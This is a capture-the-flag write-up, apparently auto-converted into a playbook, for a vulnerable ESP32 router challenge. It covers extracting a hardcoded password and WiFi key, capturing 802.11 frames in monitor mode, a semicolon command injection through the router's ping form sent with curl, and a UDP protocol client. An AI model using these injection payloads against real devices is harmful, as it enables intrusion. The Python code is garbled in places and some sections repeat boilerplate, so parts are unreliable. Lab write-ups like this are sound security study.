# Jnouner Router — Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1FA5ED2A1355FD97`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: ESP/Jnouner_Router/solve/solve.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/ESP/Jnouner_Router/solve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

Flash the firmware on an ESP32: Open the UART console:

## Concept

Flash the firmware on an ESP32: Open the UART console:

## Objective

Reproduce the documented solution for Jnouner Router — Solution and recover the flag.

## Prerequisites

- Flash the firmware on an ESP32: Open the UART console:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Flag 1 — Console Access
- Flag 2 — 802.11 TX
- Flag 3 — Admin Panel
- Flag 4 — JMP Protocol

## Tools

curl, python, strings, tshark, tcpdump

## Phases

### flag_recovery: Flag 1 — Console Access

The UART console shows a jnoun-console> prompt. The password is hardcoded in the firmware as three concatenated parts. Read the ELF strings or reverse build_admin_password() in admin.c: Flag 1 is printed on success.

Documented artifact:
p1 = "jnoun-"
p2 = "admin-"
p3 = "2022"
→ password = <REDACTED_SECRET>"

**Expected:** admin_login jnoun-admin-2022

### flag_recovery: Flag 2 — 802.11 TX

From the admin console, trigger 802.11 frame emission: WiFi credentials recovered from firmware (wifi.c, XOR key 0x37): SSID: Jnoun-3E4C PSK: LAIN_H4v3_Ajnoun Put a WiFi card into monitor mode and capture the 802.11 frames while the flooder runs. Among random noise frames, one frame (emitted at a random time between 5 and 85 seconds) contains flag 2 in its payload: Filter for non-noise frames (payload not all-random). Flag 2 appears as cleartext in the 802.11 data frame payload.

```bash
airmon-ng start wlan0
tcpdump -i wlan0mon -w capture.pcap
# or
tshark -i wlan0mon -w capture.pcap
```

**Expected:** settings          ← reveals WiFi SSID/PSK (XOR-obfuscated in firmware)
start_emitting    ← starts sending raw 802.11 data frames for 90 seconds

### flag_recovery: Flag 3 — Admin Panel

Connect to the WiFi AP (Jnoun-3E4C / LAIN_H4v3_Ajnoun). The router runs an HTTP server at http://{target_ip}. Login with default credentials: admin / admin. The /admin page contains a "ping" form that posts to /api/ping. The admin page hints: *"Parser séparateur ';'"* — the internal shell splits on ;. Inject via the target field: Flag 3 is printed to the UART console (ESP_LOGE output). Or URL-encoded via curl:

```bash
curl -b "auth=1" -X POST http://{target_ip}/api/ping \
    -d "target=x%3B+flag"
```

**Expected:** POST /api/ping
target={target_ip}; flag

### flag_recovery: Flag 4 — JMP Protocol

From the admin panel, trigger the exfiltration session: The UART console shows: The secret is JNOUNER_SECRET_EXFILTRATION. Authenticate with its SHA256 hash, then request data blocks:

```python
import socket, struct, hashlib

HOST = "{target_ip}"
PORT = 6999
MAGIC = 0x4A4D5021
SECRET = b"JNOUNER_SECRET_EXFILTRATION"

secret_hash = hashlib.sha256(SECRET).digest()

# AUTH_REQUEST: magic(4) + type(1=0x01) + hash(32)
auth_pkt = struct.pack(">IB", MAGIC, 0x01) + secret_hash
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.sendto(auth_pkt, (HOST, PORT))

# AUTH_RESPONSE: magic(4) + type(1) + status(1) + token(4)
resp, _ = sock.recvfrom(1024)
magic, ptype, status, token = <REDACTED_SECRET>">IBBI", resp[:10])
print(f"Token: <REDACTED_SECRET>")

# Request all blocks
flag = b""
for block_id in range(10):
    # DATA_REQUEST: magic(4) + type(1=0x10) + token(4) + block_id(1)
    req = struct.pack(">IBIB", MAGIC, 0x10, token, block_id)
    sock.sendto(req, (HOST, PORT))
    resp, _ = sock.recvfrom(1024)

    # DATA_RESPONSE: magic(4)+type(1)+block_id(1)+total_blocks(1)+data_len(1)+data(N)+checksum(2)
    if len(resp) IBBBB", resp[:8])
    data = resp[8:8+dlen]
    flag += data
    if bid + 1 >= total:
        break

print(flag.decode())
```

**Expected:** target=x; start_session
...
JMP Server listening on UDP:6999
PROTOCOL INITIALIZATION LEAK:
  Magic: 0x4A4D5021
  Auth hash (SHA256): 
  Hint: Secret pattern is JNOUNER_SECRET_XXXX

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `ESP/Jnouner_Router/solve/solve.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/ESP/Jnouner_Router/solve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
